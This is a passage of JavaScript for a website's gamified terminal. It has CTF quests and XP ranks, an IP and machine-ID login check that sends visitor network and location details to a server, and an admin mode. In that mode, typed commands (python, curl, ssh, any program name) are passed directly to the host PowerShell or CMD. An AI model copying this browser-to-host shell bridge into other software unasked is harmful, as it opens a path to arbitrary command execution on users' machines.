        // STRICTLY VERIFIED BY SERVER 1-IP + HARDWARE MACHINE ID LOCK (Prevents Account Takeover by Foreign IP/PC!)
        if (normalized.startsWith('login users ')) {
          const suppliedIdentity = cleaned.trim().replace(/^login\s+users\s+/i, '').trim();
          const suppliedLow = suppliedIdentity.toLowerCase();
          if (terminalUnlocked) {
            playHudSfx('tty-exec');
            printLine('[TTY0] Developer/Admin full session is already active (higher clearance than Terminal User role).', 'ok');
            return;
          }
          const apiBase = resolveCtfLeaderboardOrigin();
          const machineId = await getOrComputeMachineId();
          if (apiBase.ok) {
            printLine('[FS-AUTH] Verifying 1-IP & Hardware Machine ID binding with security vault...', 'dim');
            let vResp = null;
            let vData = null;
            try {
              vResp = await fetch(`${apiBase.base}/api/public/ctf-login-verify`, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                  identity: suppliedIdentity,
                  machineId,
                  clientId: ctfQuestState.clientId,
                  publicIp: (typeof ctfVisitorNet !== 'undefined' && ctfVisitorNet.ip) ? ctfVisitorNet.ip : '',
                  isp: (typeof ctfVisitorNet !== 'undefined' && ctfVisitorNet.isp) ? ctfVisitorNet.isp : '',
                  location: (typeof ctfVisitorNet !== 'undefined' && ctfVisitorNet.loc) ? ctfVisitorNet.loc : 'Global Node',
                  device: typeof getVisitorDeviceLabel === 'function' ? getVisitorDeviceLabel() : ''
                })
              });
              vData = await vResp.json().catch(() => null);
            } catch (_netErr) {
              vResp = null;
            }

            if (vResp && vResp.ok && vData && vData.ok && vData.profile) {
              const p = vData.profile;
              ctfQuestState.clientId = p.clientId || ctfQuestState.clientId;
              if (p.callsign) ctfQuestState.callsign = p.callsign;
              if (p.roleTitle) ctfQuestState.roleTitle = p.roleTitle;
              if (p.bio) ctfQuestState.bio = p.bio;
              if (p.socialUrl) ctfQuestState.socialUrl = p.socialUrl;
              if (p.profileSubmitted) ctfQuestState.profileSubmitted = true;
              if (p.wallOfFameSubmitted) ctfQuestState.wallOfFameSubmitted = true;
              if (Array.isArray(p.solvedQuests) && p.solvedQuests.length) {
                ctfQuestState.solvedQuests = [...new Set([...(ctfQuestState.solvedQuests || []), ...p.solvedQuests])];
              }
              ctfQuestState.terminalUserVerified = true;
              ctfQuestState.terminalAuthMethod = vData.authMethod || 'ip-login';
              ctfQuestState.terminalAuthIdentity = vData.authIdentity || suppliedLow;
              ctfQuestState.terminalAuthProof = vData.authProof || '';
              ctfQuestState.hwidTag = p.hwidTag || machineId.slice(0, 9);
              ctfQuestState.ipLockStatus = p.ipLockStatus || 'VERIFIED_1IP_HWID';
              recalcCtfProgress();
              saveCtfQuestState();
              if (typeof refreshCtfQuestHudPanel === 'function') refreshCtfQuestHudPanel();
              grantVisitorClearance(
                vData.authMethod === 'callsign-login'
                  ? `Owner Username "${p.callsign}" + 1-IP & HWID Verified (${ctfQuestState.hwidTag})`
                  : `Live Machine IP + HWID Verified (${ctfQuestState.hwidTag}) — Synced to Wall of Fame`
              );
              return;
            }

            if (vData && vData.ok === false) {
              playHudSfx('tty-deny');
              printLine(vData.error || '[FS-AUTH // ACCESS DENIED] Identity or IP Lock verification failed.', 'warn');
              if (vData.code === 'UNKNOWN_OPERATOR_HANDLE') {
                printLine('[TIP] Authenticate with your own live IP endpoint first ("myip" / "ifconfig"), then submit your unique Hall of Fame username inside "MY PROFILE & FINISHED"!', 'sys');
              }
              return;
            }
          }

          // Strict offline fallback (ONLY allows exact live IP match on local device — never arbitrary usernames offline!)
          const liveIps = getKnownLiveVisitorIps();
          if (suppliedLow && liveIps.includes(suppliedLow)) {
            const proof = await computeTerminalAuthProof('ip-login', suppliedLow);
            ctfQuestState.terminalUserVerified = true;
            ctfQuestState.terminalAuthMethod = 'ip-login';
            ctfQuestState.terminalAuthIdentity = suppliedLow;
            ctfQuestState.terminalAuthProof = proof;
            saveCtfQuestState();
            reportTerminalProbe('login users [VERIFIED_LIVE_IP]', 'VISITOR_UNLOCKED');
            grantVisitorClearance('Live Machine IP Verified — Terminal User Clearance Active');
            return;
          }

          reportTerminalProbe(cleaned, 'FAILED_NODE_BIND_AUTH');
          playHudSfx('tty-deny');
          printLine('[FS-AUTH // IDENTITY MISMATCH] Supplied parameter does not match your real live IP address or IP-locked registered username. Attempt logged.', 'warn');
          printLine('[RECON HINT] Inspect your active node via "myip" / "ifconfig" / "whoami", then retry personal binding.', 'sys');
          return;
        }

        reportTerminalProbe(cleaned, 'FAILED_AUTH');
        playHudSfx('tty-deny');
        printLine('[GATE DENIED] Sequence rejected by FS-SHIELD. Probe recorded.', 'warn');
        printLine('[QUEST] Crack the operator login sequence or earn clearance rank through real skill — type "quests", "ls", "myip", or "challenge".', 'sys');
        return;
      }

      cmdHistory.push(cleaned);
      if (cmdHistory.length > 50) cmdHistory.shift();
      historyIdx = -1;

      printLine(`${promptPrefixEl.textContent} ${cleaned}`, 'user');

      const parts = normalized.split(' ');
      const cmd = parts[0];
      const arg = parts[1] || '';
      const restArgs = cleaned.slice(cmd.length).trim();

      // 3-Layer Randomized Cybersecurity Professional CTF Labyrinth (Available before unlocking!)
      if (!terminalUnlocked && (cmd === 'challenge' || cmd === 'ctf' || cmd === 'labyrinth')) {
        playHudSfx('tty-exec');
        if (arg === 'next' || arg === 'new' || arg === 'random') {
          rotateCtfChallenge();
        } else if (arg === 'reset') {
          ctfStageIdx = 0;
          hintUsedThisLayer = false;
        }
        reportTerminalProbe(cleaned, 'CHALLENGE_VIEWED');
        printActiveCtfChallenge();
        return;
      }

      if (!terminalUnlocked && cmd === 'hint') {
        playHudSfx('tty-exec');
        const activeQuest = getActiveQuest();
        const ch = getActiveCtfChallenge();
        reportTerminalProbe(cleaned, 'CHALLENGE_HINT');
        if (activeQuest && !ctfQuestState.solvedQuests.includes(activeQuest.id)) {
          printLine(`[QUEST HINT // ${activeQuest.id} (${activeQuest.tierLabel})] ${activeQuest.hint}`, 'sys');
          if (activeQuest.toolHint && activeQuest.toolHint !== 'status') {
            printLine(`[SUGGESTED CLI TOOL] Try built-in "${activeQuest.toolHint}" (run "tools" for syntax) • Submit via "flag <answer>"`, 'dim');
          }
          return;
        }
        if (hintUsedThisLayer) {
          printLine(`[HINT LIMIT // ${ch.id}] Nudge already issued for Layer ${ctfStageIdx + 1}/3 — try "challenge next" or "hop next".`, 'warn');
        } else {
          hintUsedThisLayer = true;
          printLine(`[DRILL HINT // LAYER ${ctfStageIdx + 1}/3 :: ${ch.id}] ${ch.hint}`, 'sys');
          printLine('Submit your solution using: verify <answer>', 'dim');
        }
        return;
      }

      // Built-in Sandboxed CTF Toolkit & 100-Quest Progression Commands (Works in BOTH Locked & Sector Mirage modes!)
      if (!terminalUnlocked && tryRunCtfToolkitCommand(cmd, restArgs, cleaned)) {
        return;
      }

      if (!terminalUnlocked && (cmd === 'verify' || cmd === 'solve' || cmd === 'answer' || cmd === 'flag')) {
        const ch = getActiveCtfChallenge();
        const activeQuest = getActiveQuest();
        const attempt = restArgs.toLowerCase().replace(/\s+/g, ' ').trim();
        if (!attempt) {
          playHudSfx('tty-deny');
          printLine(`[USAGE] Submit active Quest flag ("flag <answer>") or Drill answer ("verify <answer>").`, 'warn');
          return;
        }

        // 1. Check 100-Challenge Real-World CTF Campaign FIRST!
        if (activeQuest && isQuestUnlocked(activeQuest) && activeQuest.answers.includes(attempt)) {
          const alreadyDone = ctfQuestState.solvedQuests.includes(activeQuest.id);
          const prevRank = ctfQuestState.rank;
          if (!alreadyDone) {
            ctfQuestState.solvedQuests.push(activeQuest.id);
            if (!ctfQuestState.solvedMeta) ctfQuestState.solvedMeta = {};
            ctfQuestState.solvedMeta[activeQuest.id] = { ts: new Date().toISOString() };
            ctfQuestState.xp += activeQuest.xp;
            ctfQuestState.rank = computeCtfRank(ctfQuestState.solvedQuests, ctfQuestState.xp);
          }
          const rankedUp = ctfQuestState.rank > prevRank;
          const nextQ = findNextUnsolvedQuest(activeQuest.tier, activeQuest.num) || findNextUnsolvedQuest('', activeQuest.num);
          if (nextQ) ctfQuestState.activeQuestNum = nextQ.num;
          saveCtfQuestState();
          syncCtfLeaderboardProfile();
          playHudSfx('tty-auth-ok');
          reportTerminalProbe(cleaned, ctfQuestState.rank >= 3 && prevRank < 3 ? 'CHALLENGE_SOLVED' : 'CHALLENGE_STAGE_CLEARED', {
            challengeId: activeQuest.id,
            challengeTopic: activeQuest.title,
            challengeStage: ctfQuestState.rank
          });
          printLine(
            alreadyDone
              ? `[REPLAY VERIFIED // ${activeQuest.id}] Already solved (${ctfQuestState.solvedQuests.length}/${CTF_QUEST_CHAIN.length} • ${ctfQuestState.xp} XP).`
              : `[QUEST CLEARED // ${activeQuest.id} • ${activeQuest.tierLabel}] +${activeQuest.xp} XP! (${ctfQuestState.solvedQuests.length}/${CTF_QUEST_CHAIN.length} Solved • ${ctfQuestState.xp}/${CTF_TOTAL_XP_POOL} XP)`,
            'ok'
          );
          if (activeQuest.lesson) {
            printLine(`[CAREER TAKEAWAY] ${activeQuest.lesson}`, 'sys');
          }
          if (rankedUp) {
            const newDef = CTF_RANK_DEFS[ctfQuestState.rank];
            printLine(`[★ RANK ELEVATION ★] Promoted to ${newDef.title}! Unlocked: ${newDef.unlock}`, 'ok');
          }
          if (typeof syncCtfMultiHudSeals === 'function') syncCtfMultiHudSeals();
          if (typeof refreshCtfQuestHudPanel === 'function') refreshCtfQuestHudPanel();
          if (ctfQuestState.solvedQuests.length >= CTF_QUEST_CHAIN.length || ctfQuestState.rank >= 9) {
            if (getTerminalRole() !== 'admin' && getTerminalRole() !== 'user') setTerminalRole('user');
            try {
              global.dispatchEvent(new CustomEvent('fs:terminal-auth-changed', {
                detail: { unlocked: isTerminalAuthorized(), fullWorldUnlocked: true, viewerUnlocked: true, role: getTerminalRole() || 'user' }
              }));
            } catch (_e) { /* ignore */ }
            printLine(`[★ CISO GRANDMASTER WHITE-HAT ★] You conquered ALL ${CTF_QUEST_CHAIN.length}/${CTF_QUEST_CHAIN.length} Big Arena Challenges (${CTF_TOTAL_XP_POOL.toLocaleString()} XP)!`, 'ok');
            printLine('[🌍 FULL WORLD ACCESS UNLOCKED] Live Cyber Warfare, Live Attacked Websites, Passive OSINT, Global Infrastructure & Real-Time Threat Globe are now FULLY OPEN! Type "world" or click the WORLD tab!', 'access');
          } else if (ctfQuestState.rank >= 3 && getTerminalRole() !== 'user') {
            grantVisitorClearance('Rank 3 Achieved — Sector Mirage & World Preview Unlocked', true);
          } else if (nextQ) {
            printLine(`[AUTO-HOP -> ${nextQ.id} // ${nextQ.tierLabel} • ${nextQ.domain} • +${nextQ.xp} XP] ${nextQ.title}`, 'access');
            printLine(`TASK: ${nextQ.prompt}`, 'sys');
            printLine(`Tip: Solve this now ("flag <ans>") or jump anywhere via "hop <1-${CTF_QUEST_CHAIN.length}>" / "quests".`, 'dim');
          }
          return;
        }

        // 2. Check 3-Layer 18-Module Randomized CTF Drill!
        if (ch.answers.includes(attempt)) {
          if (getTerminalRole() === 'user') {
            ctfQuestState.xp += 50;
            ctfQuestState.rank = computeCtfRank(ctfQuestState.solvedQuests, ctfQuestState.xp);
            saveCtfQuestState();
            reportTerminalProbe(cleaned, 'CHALLENGE_SOLVED');
            printLine(`[BONUS DRILL CLEARED // ${ch.id}] +50 Bonus XP! Rotate via "challenge next" or continue ${CTF_QUEST_CHAIN.length}-Quest Campaign via "hop next".`, 'ok');
            if (typeof syncCtfMultiHudSeals === 'function') syncCtfMultiHudSeals();
            return;
          }
          if (ctfStageIdx < 2) {
            const clearedLayer = ctfStageIdx + 1;
            ctfQuestState.xp += 100;
            ctfQuestState.rank = Math.max(ctfQuestState.rank, clearedLayer);
            saveCtfQuestState();
            reportTerminalProbe(cleaned, 'CHALLENGE_STAGE_CLEARED', { challengeStage: clearedLayer });
            playHudSfx('tty-auth-ok');
            ctfStageIdx += 1;
            hintUsedThisLayer = false;
            printLine(`[SEAL ${clearedLayer}/3 BREACHED // ${ch.id}] +100 XP! Elevated to ${CTF_RANKS[ctfQuestState.rank]}...`, 'ok');
            printActiveCtfChallenge();
            if (typeof refreshCtfQuestHudPanel === 'function') refreshCtfQuestHudPanel();
            return;
          }
          ctfQuestState.xp += 150;
          ctfQuestState.rank = Math.max(ctfQuestState.rank, 3);
          saveCtfQuestState();
          reportTerminalProbe(cleaned, 'CHALLENGE_SOLVED', { challengeStage: 3 });
          printLine(`[FINAL SEAL 3/3 BREACHED // ${ch.id}] All 3 Labyrinth CTF layers decrypted!`, 'ok');
          ctfStageIdx = 0;
          hintUsedThisLayer = false;
          if (typeof refreshCtfQuestHudPanel === 'function') refreshCtfQuestHudPanel();
          grantVisitorClearance('3-Layer Labyrinth CTF Cleared — Sector Mirage Granted', true);
          return;
        }
        reportTerminalProbe(cleaned, 'CHALLENGE_FAILED');
        playHudSfx('tty-deny');
        printLine(`[SEAL HELD] "${attempt}" did not match ${activeQuest?.id || 'CTF-001'} or ${ch.id}. Try "hint", "tools", or "hop next".`, 'warn');
        return;
      }

      // Mobile & Desktop 1-Tap Toggle for the 6-Panel Animated Multi-HUD CTF Guide Stage
      if (!terminalUnlocked && (cmd === 'ctf-hud' || cmd === 'hud' || cmd === 'guide' || cmd === 'mechanics')) {
        playHudSfx('tty-exec');
        if (typeof toggleMobileCtfHudDrawer === 'function') {
          toggleMobileCtfHudDrawer(true);
        }
        printLine('[MULTI-HUD] 6-Panel Holographic CTF Mechanics & Playbook Matrix active.', 'ok');
        return;
      }

      if (cmd === 'clear' || cmd === 'cls') {
        playHudSfx('tty-exec');
        outputEl.textContent = '';
        printLine(terminalUnlocked ? 'TTY0 buffer cleared. Companion Deck remains active.' : 'Console buffer cleared. Type "help" for directives.', 'dim');
        return;
      }

      if (cmd === 'exit') {
        playHudSfx('close');
        closeOverlay(overlay);
        return;
      }

      if (cmd === 'status') {
        playHudSfx('tty-exec');
        const fps = global.FS_HOLO ? global.FS_HOLO.getFps() : 60;
        const aes = global.FS_SOURCE_GUARD && global.FS_SOURCE_GUARD.isAesVerified() ? 'AES-256-GCM VERIFIED' : 'AES-256-GCM READY';
        printLine(`TERMINAL : FS-OS // TERMINAL REV 3.0 (${terminalUnlocked ? 'AGENTIC CYBERDECK ACTIVE' : 'RESTRICTED MODE'})`, 'ok');
        printLine(`VIEWPORT : ${global.innerWidth}x${global.innerHeight} @ ${fps} FPS`, 'sys');
        printLine(`CRYPTO   : ${aes} // STRICT CSP ENFORCED`, 'ok');
        if (terminalUnlocked) {
          printLine(`HOST PC  : ${hostAuthState.authenticated ? `AUTHENTICATED (${hostAuthState.sysinfo?.hostname || 'LOCALHOST'})` : 'LOCKED (Run "auth" or log into /fs-command-vault)'}`, hostAuthState.authenticated ? 'ok' : 'warn');
          setCompanionOpen(true, 'sysmon');
        }
        return;
      }

      if (cmd === 'nav' || cmd === 'navigate') {
        playHudSfx('open');
        closeOverlay(overlay);
        if (global.FS_WORLD && typeof global.FS_WORLD.openNavigator === 'function') {
          global.FS_WORLD.openNavigator('route');
        }
        return;
      }

      if (cmd === 'help' && !terminalUnlocked) {
        const isVisitor = getTerminalRole() === 'user' || isFullWorldAuthorized();
        playHudSfx('tty-exec');
        printLine(isVisitor ? `SECTOR MIRAGE & ${CTF_QUEST_CHAIN.length}-QUEST BIG ARENA (mirage@fs-os):` : `${CTF_QUEST_CHAIN.length}-QUEST BIG ARENA CTF (fs-os@tty0):`, 'ok');
        printLine(`  quests [tier|page] — Browse all ${CTF_QUEST_CHAIN.length} challenges (easy | normal | hard | elite)`, 'ok');
        printLine('  boxes / scan <box> — Enumerate 5 Virtual Cyber-Range Machines (lab-vault-01..lab-soc-05)', 'access');
        printLine('  bounties / cvss    — Explore 15 Bug-Bounty Triage Cases & calculate CVSS v3.1 scores', 'access');
        printLine('  world-preview      — Preview Real-Time Global Cyber Attacks inside WORLD (Full unlock at R9!)', 'ok');
        printLine(`  hop <1-${CTF_QUEST_CHAIN.length}|next>   — Jump directly to any unlocked quest or next unsolved task`, 'ok');
        printLine(`  tracks / profile   — View career domains, XP (${CTF_TOTAL_XP_POOL.toLocaleString()} pool) & Rank 0->9`, 'ok');
        printLine('  ls / cat <file>    — Inspect 14 virtual lab & forensic evidence files', 'sys');
        printLine('  tools              — List all 21 built-in decoders, scanners & analyzers', 'sys');
        printLine('  flag <ans> / hint  — Submit solution for XP & Rank elevation, or request a hint', 'ok');
        if (isVisitor) {
          printLine('  world / vdisplay / cctv / anon / browser / leak / logout — Unlocked modules', 'ok');
        }
        printLine('  nav / status / clear / exit — Public GPS Navigator, terminal stats, or close deck', 'dim');
        return;
      }

      if (!terminalUnlocked) {
        const isVisitor = getTerminalRole() === 'user';
        if (isVisitor && (cmd === 'vdisplay' || cmd === 'vscreen' || cmd === 'desktop')) {
          playHudSfx('open');
          toggleVirtualDisplay(true, true, false);
          return;
        }
        if (isVisitor && (cmd === 'cctv' || cmd === 'vcctv')) {
          playHudSfx('open');
          toggleVirtualDisplay(true, true, false);
          setTimeout(() => launchVirtualApp('vcctv'), 120);
          return;
        }
        if (isVisitor && (cmd === 'anon' || cmd === 'vanon' || cmd === 'anonymous')) {
          playHudSfx('open');
          toggleVirtualDisplay(true, true, false);
          setTimeout(() => launchVirtualApp('vanon'), 120);
          return;
        }
        if (isVisitor && (cmd === 'browser' || cmd === 'vbrowser')) {
          playHudSfx('open');
          toggleVirtualDisplay(true, true, false);
          setTimeout(() => launchVirtualApp('vbrowser'), 120);
          return;
        }
        if (isVisitor && (cmd === 'leak' || cmd === 'vleak' || cmd === 'leakcheck')) {
          playHudSfx('open');
          toggleVirtualDisplay(true, true, false);
          setTimeout(() => launchVirtualApp('vleak'), 120);
          return;
        }
        if (isVisitor && cmd === 'world') {
          playHudSfx('open');
          closeOverlay(overlay);
          if (global.FS_WORLD && typeof global.FS_WORLD.open === 'function') global.FS_WORLD.open();
          return;
        }
        if (isVisitor && cmd === 'whoami') {
          playHudSfx('tty-exec');
          printLine(`mirage@fs-os (${CTF_RANKS[Math.max(3, ctfQuestState.rank)]} • ${ctfQuestState.xp} XP • Sector Mirage Active — type "quests" to climb toward Rank 5!)`, 'ok');
          return;
        }
        if (isVisitor && cmd === 'logout') {
          resetVDisplaySession(false);
          setTerminalRole('');
          toggleVirtualDisplay(false);
          syncTerminalLockUi();
          if (global.FS_WORLD && typeof global.FS_WORLD.close === 'function') global.FS_WORLD.close();
          printLine('[MIRAGE] Sector Mirage session sealed cleanly.', 'warn');
          return;
        }
        reportTerminalProbe(cleaned, isVisitor ? 'ADMIN_RESTRICTED_PROBE' : 'BLOCKED');
        playHudSfx('tty-deny');
        if (!renderEnigmaticDecoyResponse(cleaned, cmd, normalized)) {
          printLine(
            isVisitor
              ? `[SECTOR MIRAGE // SEALED] Directive "${cmd}" did not match an unlocked module. Type "quests", "tools", or "ls" to inspect deeper CTF artifacts.`
              : `[SEALED LABYRINTH // RANK ${ctfQuestState.rank}/5] Directive "${cmd}" did not unlock a gate. Type "quests", "ls", "tools", or "challenge" to test your skills.`,
            'warn'
          );
        }
        return;
      }

      // --- DIRECT HOST SHELL MODE & FULL DEVELOPER CLI ROUTER (python, pip, node, npm, npx, git, gh, winget, etc.) ---
      const DEV_CLI_CMDS = new Set([
        'python', 'python3', 'py', 'pip', 'pip3', 'node', 'npm', 'npx', 'yarn', 'pnpm',
        'git', 'gh', 'winget', 'choco', 'dotnet', 'java', 'javac', 'cargo', 'rustc',
        'go', 'docker', 'wsl', 'curl', 'ssh', 'scp', 'tar', 'where', 'composer', 'php'
      ]);
      if (DEV_CLI_CMDS.has(cmd)) {
        runHostShellCommand('powershell', cleaned);
        return;
      }
      if ((activeShellMode === 'powershell' || activeShellMode === 'cmd') && !['fs-os', 'logout', 'deck', 'auth', 'help', 'update', 'settings', 'config', 'programs', 'apps', 'vdisplay', 'vscreen', 'desktop', 'keyboard', 'kbd', 'dock-kbd', 'reset-layout', 'intro', 'reboot', 'world'].includes(cmd)) {
        runHostShellCommand(activeShellMode, cleaned);
        return;
      }

      // --- SMART AGENTIC NATURAL-LANGUAGE INTENT & UNIVERSAL PROGRAM ROUTER ---
      if (cmd === 'agent' || /^(open|launch|start|show|check|list|run)\s+/.test(normalized)) {
        const phrase = cmd === 'agent' ? restArgs.toLowerCase() : normalized;
        if (/^(open|launch|start)\s+(google\s*browser|chrome|google|browser)(\s+https?:\/\/\S+)?/.test(phrase)) {
          const urlMatch = cleaned.match(/https?:\/\/\S+/i);
          printLine('[FS-AGENT] Intent: Launch Desktop Web Browser -> Dispatching Host Launcher...', 'access');
          launchHostApp('chrome', urlMatch ? urlMatch[0] : 'https://www.google.com');
          return;
        }
        if (/^(launch|start)\s+(powershell|pwsh|cmd)\s+window$/.test(phrase)) {
          const targetShell = phrase.includes('cmd') ? 'cmd' : 'powershell';
          printLine(`[FS-AGENT] Intent: Spawn Native ${targetShell.toUpperCase()} Desktop Window...`, 'access');
          launchHostApp(targetShell);
          return;
        }
        if (/^(open|run|start|launch)\s+(powershell|pwsh)\b(.*)$/.test(phrase)) {
          const sub = cleaned.replace(/^(agent\s+)?(open|run|start|launch)\s+(powershell|pwsh)\s*/i, '').trim();
          printLine('[FS-AGENT] Intent: Activating Authentic Windows PowerShell Console Stage...', 'access');
          enterPowerShellConsole(sub);
          return;
        }
        if (/^(open|run|start|launch)\s+cmd\b(.*)$/.test(phrase)) {
          const sub = cleaned.replace(/^(agent\s+)?(open|run|start|launch)\s+cmd\s*/i, '').trim();
          printLine('[FS-AGENT] Intent: Activating Real Windows CMD Console Stage...', 'access');
          enterCmdConsole(sub);
          return;
        }
        if (/update|upgrade|refresh/.test(phrase)) {
          runDeckUpdate(false);
          return;
        }
        if (/setting|config|theme|font/.test(phrase)) {
          printLine('[FS-AGENT] Intent: Opening Cyberdeck Configuration Studio...', 'access');
          setCompanionOpen(true, 'settings');
          return;
        }
        if (/program|apps|application|software/.test(phrase) && !/^(open|launch|start|run)\s+/.test(phrase)) {
          printLine('[FS-AGENT] Intent: Loading Host Computer Programs Catalog...', 'access');
          setCompanionOpen(true, 'programs');
          if (hostAuthState.authenticated && !hostAuthState.programsData) fetchHostPrograms();
          return;
        }
        if (/files|folder|directory/.test(phrase) && !/^(open|launch|start)\s+(explorer|files|folder)$/.test(phrase)) {
          printLine('[FS-AGENT] Intent: Mount Real Host Directory Explorer in Center Stage...', 'access');
          fetchHostDirectory('');
          return;
        }
        if (/cpu|ram|memory|hardware|system|sysmon/.test(phrase)) {
          printLine('[FS-AGENT] Intent: Open Real-Time Host Hardware Monitor in Center Stage...', 'access');
          fetchHostSysinfo(true);
          setCompanionOpen(true, 'sysmon');
          return;
        }
        if (/ip\s*address|network|ifconfig/.test(phrase)) {
          printLine('[FS-AGENT] Intent: Open Full Network & IP Telemetry Matrix...', 'access');
          setCompanionOpen(true, 'network');
          return;
        }
        if (/satellite/.test(phrase)) {
          printLine('[FS-AGENT] Intent: Open Live 322 3D Satellites Telemetry Table...', 'access');
          setCompanionOpen(true, 'satellites');
          fetchSatellitesForDeck();
          return;
        }
        if (/threat|attack|cyber/.test(phrase)) {
          printLine('[FS-AGENT] Intent: Open Real-Time Global Cyber Attacks Matrix...', 'access');
          setCompanionOpen(true, 'threats');
          fetchThreatsForDeck();
          return;
        }
        // Universal Localhost Program Launcher: `open <any program>`, `run <any program>`, `start <any program>`, `launch <any program>`
        if (/^(open|launch|start|run)\s+/.test(phrase)) {
          const targetProg = cleaned.replace(/^(agent\s+)?(open|launch|start|run)\s+/i, '').trim();
          if (targetProg) {
            printLine(`[FS-AGENT] Universal Host Launcher -> "${targetProg}"...`, 'access');
            launchHostApp(targetProg);
            return;
          }
        }
      }

      playDeckSfx('tty-exec');

      const routes = {
        home: 'index.html',
        landing: 'index.html',
        gallery: 'gallery.html',
        projects: 'gallery.html',
        crafts: 'gallery.html',
        store: 'store.html',
        about: 'about.html',
        security: 'security.html',
        contact: 'about.html#contact-sector',
        privacy: 'privacy-policy.html',
        terms: 'terms.html'
      };

      if (cmd === 'help') {
        printLine(`TERMINAL DECK // FS-OS // CYBERDECK v${deckManifest.version || '12.0.0'} DIRECTIVES:`, 'ok');
        printLine('  [SYSTEM / CFG] update | vdisplay [full|hide] | keyboard / kbd | dock-kbd | reset-layout | intro | settings', 'ok');
        printLine('  [DEV / SHELL]  python [args] | pip [args] | node [args] | npm [args] | git [args] | gh [args] | powershell | cmd', 'ok');
        printLine('  [PC PROGRAMS]  programs | apps | open <any-app> | run <any-app> | launch <any-app>', 'sys');
        printLine('  [FILES / SYS]  files / dir / ls | cd <path> | neofetch / sysmon | ps | top | dmesg', 'sys');
        printLine('  [TELEMETRY]    ip | ifconfig | netstat | ping | satellites | threats | scan <domain> | audit', 'sys');
        printLine('  [PLATFORM]     world | incidents | archive | stats | defense | goto <page> | logout', 'sys');
      } else if (cmd === 'vdisplay' || cmd === 'vscreen' || cmd === 'desktop') {
        if (arg === 'hide' || arg === 'off' || arg === 'close') {
          toggleVirtualDisplay(false);
          printLine('[VIRTUAL DISPLAY] Virtual Screen Display hidden.', 'ok');
        } else if (arg === 'full' || arg === 'fullscreen') {
          toggleVirtualDisplay(true, true, true);
          printLine('[VIRTUAL DISPLAY] Booting CyberDeckOS v12.0 NEON APEX in FULL SCREEN MODE (3.2s fast boot)...', 'ok');
        } else {
          toggleVirtualDisplay(true, false, true);
          printLine('[VIRTUAL DISPLAY] Booting CyberDeckOS v12.0 NEON APEX Virtual Screen Display (3.2s fast boot)...', 'ok');
        }
      } else if (cmd === 'update' || cmd === 'fs-update' || cmd === 'upgrade') {
        if (['git', 'github', 'npm', 'all', 'full', 'backup'].includes(arg)) {
          const modeMap = arg === 'github' ? 'git' : arg === 'full' ? 'all' : arg;
          const targetArg = parts[2] || 'all';
          runDeckRepoUpdate(modeMap, targetArg);
        } else {
          runDeckUpdate(false);
        }
      } else if (cmd === 'backup') {
        runDeckRepoUpdate('backup', arg || 'all');
      } else if (cmd === 'keyboard' || cmd === 'kbd') {
        toggleFloatingKeyboard();
        printLine(`[TOUCH KEYBOARD] Touch-Screen Keyboard ${kbdVisible ? (deckLayout.kbdDocked ? 'DOCKED' : 'FLOATING') : 'HIDDEN'}.`, 'ok');
      } else if (cmd === 'dock-kbd' || cmd === 'undock-kbd') {
        toggleKeyboardDock();
        printLine(`[TOUCH KEYBOARD] Keyboard switched to ${deckLayout.kbdDocked ? 'DOCKED AUTO-FIT' : 'UNDOCKED FLOATING'} mode.`, 'ok');
      } else if (cmd === 'reset-layout' || cmd === 'layout') {
        resetDeckLayout();
      } else if (cmd === 'intro' || cmd === 'reboot') {
        playCyberdeckIntro(null, true);
        printLine('[KERNEL] Replaying Futuristic Softwares Cinematic Matrix & 3D Earth Splash...', 'access');
      } else if (cmd === 'settings' || cmd === 'config') {
        setCompanionOpen(true, 'settings');
        printLine('[CONFIG] Cyberdeck Configuration Studio opened in Center Stage.', 'ok');
      } else if (cmd === 'theme') {
        const key = arg.toLowerCase();
        if (!key || !DECK_THEMES[key]) {
          printLine(`Available Cyberdeck Themes: ${Object.keys(DECK_THEMES).join(', ')}`, 'sys');
          printLine('Usage: theme matrix-green  (or open "settings")', 'dim');
        } else {
          const t = DECK_THEMES[key];
          deckPrefs.theme = key;
          deckPrefs.accentColor = t.accent;
          deckPrefs.fontColor = t.fg;
          saveDeckPrefs();
          applyDeckPrefsToDom();
          renderBottomDockCards();
          if (activeDeckTab === 'settings') renderCompanionBody();
          printLine(`[THEME] Applied Cyberdeck theme: ${t.name}.`, 'ok');
        }
      } else if (cmd === 'fontsize') {
        const sz = Number(arg);
        if (!Number.isFinite(sz) || sz < 10 || sz > 18) {
          printLine('Usage: fontsize <10..18>  (e.g. fontsize 14)', 'warn');
        } else {
          deckPrefs.fontSize = Math.round(sz);
          saveDeckPrefs();
          applyDeckPrefsToDom();
          renderBottomDockCards();
          if (activeDeckTab === 'settings') renderCompanionBody();
          printLine(`[FONT] Terminal font size set to ${deckPrefs.fontSize}px.`, 'ok');
        }
      } else if (cmd === 'programs' || cmd === 'apps') {
        setCompanionOpen(true, 'programs');
        if (hostAuthState.authenticated) {
          fetchHostPrograms().then((d) => {
            if (d) printLine(`[PROGRAMS] Indexed ${d.total} real PC applications & Windows tools in Center Stage.`, 'ok');
          });
        } else {
          printLine('[PROGRAMS] Program Launcher opened in Center Stage (AUTH HOST to scan all Windows Start Menu apps).', 'sys');
        }
      } else if (cmd === 'fs-os') {
        activeShellMode = 'fs-os';
        syncTerminalLockUi();
        printLine('[SHELL MODE] Returned to FS-OS Agentic console.', 'ok');
      } else if (cmd === 'deck') {
        setCompanionOpen(!companionVisible);
        printLine(`[HUD DECK] Full-Screen Cyberdeck OS ${companionVisible ? 'ACTIVATED' : 'MINIMIZED'}.`, 'ok');
      } else if (cmd === 'auth') {
        if (hostAuthState.authenticated) {
          printLine(`[HOST BRIDGE] Already cryptographically verified on ${hostAuthState.sysinfo?.hostname || 'localhost'}.`, 'ok');
          setCompanionOpen(true, 'sysmon');
        } else {
          hostAuthState.showAuthBox = true;
          setCompanionOpen(true, 'sysmon');
          printLine('[HOST AUTH] Enter your Admin Vault credentials in the masked form to unlock real Host PC PowerShell & Program Launcher.', 'access');
        }
      } else if (cmd === 'powershell' || cmd === 'pwsh') {
        enterPowerShellConsole(restArgs);
      } else if (cmd === 'cmd') {
        enterCmdConsole(restArgs);
      } else if (cmd === 'files' || cmd === 'dir') {
        if (hostAuthState.authenticated) {
          fetchHostDirectory(restArgs || '');
        } else {
          setCompanionOpen(true, 'files');
          printLine('README.md   manifest.txt   security.conf   status.log  (Authenticate Host Bridge for real PC folders)', 'sys');
        }
      } else if (cmd === 'cd') {
        if (hostAuthState.authenticated) {
          fetchHostDirectory(restArgs || '');
        } else {
